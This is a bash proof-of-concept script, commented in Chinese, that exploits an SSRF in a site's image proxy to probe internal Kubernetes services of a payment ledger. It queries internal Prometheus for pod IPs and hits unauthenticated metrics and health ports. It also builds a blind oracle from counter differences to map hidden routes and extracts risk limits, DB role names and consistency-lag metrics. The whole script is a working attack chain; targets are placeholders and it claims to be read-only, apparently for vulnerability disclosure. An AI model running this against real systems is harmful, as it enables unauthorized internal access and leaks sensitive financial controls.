#!/usr/bin/env bash
# ledger 微服务运维端口未鉴权 —— 经图片代理 SSRF 内网只读探测
# 前置：<SITE> 存在 url 驱动的回显 SSRF；能经它访问内网 Prometheus 与 ledger pod
# 全程匿名、只读 GET，不做任何写入/资金操作

BASE='https://<SITE>'
PROXY="$BASE/cdn/images"
rnd(){ python3 -c "import random;print(''.join(random.choice('abcdef0123456789') for _ in range(10)))"; }

fetch(){  # $1 = 内网 URL
  curl -sS --noproxy '*' -m 20 -G --data-urlencode "url=$1" \
       "$PROXY/$(rnd)_x/" -o /tmp/ops.bin -w '%{http_code} %{size_download}\n'
  head -c 500 /tmp/ops.bin; echo
}

# 0) 阴性对照：不带 url，应返回站点自己的 404 模板（本例 7194B）
curl -sS --noproxy '*' -m 10 -o /dev/null -w 'baseline %{http_code} %{size_download}\n' \
  "$PROXY/$(rnd)_c/"

# 1) 从内网 Prometheus 现查 ledger 命名空间 pod IP（pod 会漂移，别写死）
fetch 'http://prometheus.<cluster>.<env>.<brand>.pro/api/v1/query?query=kube_pod_info{namespace="<app>-ledger"}'
# python 解析 data.result[].metric.pod / pod_ip

# 2) 运维端口逐个探
for hp in \
  "<ledger-api-ip>:9090/healthz" \
  "<ledger-api-ip>:9090/readyz" \
  "<ledger-api-ip>:9090/metrics" \
  "<sealer-ip>:9467/metrics" \
  "<verifier-ip>:9468/metrics" \
  "<notifier-ip>:9466/metrics" \
  "<capture-exporter-ip>:9465/metrics" ; do
    echo "=== $hp"
    fetch "http://$hp"
done

# 3) 从 ledger-api metrics 抽路由与签名主体
fetch "http://<ledger-api-ip>:9090/metrics" > /tmp/ledger_metrics.txt
grep -o 'route="[a-z_]*"' /tmp/ledger_metrics.txt | sort -u
grep 'key_verifications_total{' /tmp/ledger_metrics.txt

# ======================================================================
# 4) 【盲 oracle】业务接口匿名 404 掩码时，用 ledger 自己的 metrics 计数差
#    判定某个路径是否真实存在于路由表
#    判据：目标路由存在 → ledger_api_requests_total{route="<name>",status="404"} +1，unmatched 不变
#          目标路由不存在 → unmatched +1
# ======================================================================
ORACLE=http://<ledger-api-ip>:9090
snap(){  # 拉一次 metrics 的两个关键计数
  fetch "$ORACLE/metrics" >/dev/null 2>&1
  curl -sS --noproxy '*' -m 20 -G --data-urlencode "url=$ORACLE/metrics" \
    "$PROXY/$(rnd)_m/" -o /tmp/m.txt
  echo "unmatched=$(grep -c 'route="unmatched"' /tmp/m.txt)"
  grep 'ledger_api_requests_total{' /tmp/m.txt | grep 'status="404"'
}

# 基线
snap

# 探测一条候选路径（示例：GET owner balances）
fetch "http://<ledger-api-ip>:9090/v1/owners/<uuid>/balances"
snap   # 期望：route="owner_balances",status="404" 的值 +1，unmatched 不变

# 校准：5 条随机路径后 unmatched 应精确 +5
for i in 1 2 3 4 5; do
  fetch "http://<ledger-api-ip>:9090/__nope_$(rnd)" >/dev/null
done
snap

# ======================================================================
# 5) 【资金面参数】四个账本组件 /metrics 里直接给出风控/限额/一致性滞后量
#    capture-exporter(9465): ledger_role_sessions        —— 账本 DB 角色名 + 连接配额
#                            ledger_outbox_committed    —— outbox→Kafka Connect 提交位移
#                            ledger_capture_gap_records —— 捕获缺口记录数
#    integrity-verifier(9468): ledger_integrity_verify_deferred_windows —— 校验滞后窗口
#                            ledger_client_volume_threshold_minor        —— 客户端级出入金阈值
#                                                                         （minor 单位=分，非元）
#    notifier(9466) / integrity-sealer(9467) 同构暴露，均无鉴权
# ======================================================================
for hp in "<capture-exporter-ip>:9465" "<notifier-ip>:9466" "<sealer-ip>:9467" "<verifier-ip>:9468"; do
  echo "=== $hp/metrics"
  curl -sS --noproxy '*' -m 20 -G --data-urlencode "url=http://$hp/metrics" \
       "$PROXY/$(rnd)_ledger/" -o "/tmp/$(echo "$hp" | tr ':/' '__').metrics" \
       -w '%{http_code} %{size_download}\n'
done
grep -hE '^ledger_(role_sessions|outbox_committed|capture_gap_records|integrity_verify_deferred_windows|client_volume_threshold_minor)' \
  /tmp/*__*.metrics
# 判据：HTTP 200 + Content-Type: text/plain; version=0.0.4，且正文出现上述指标名即成立
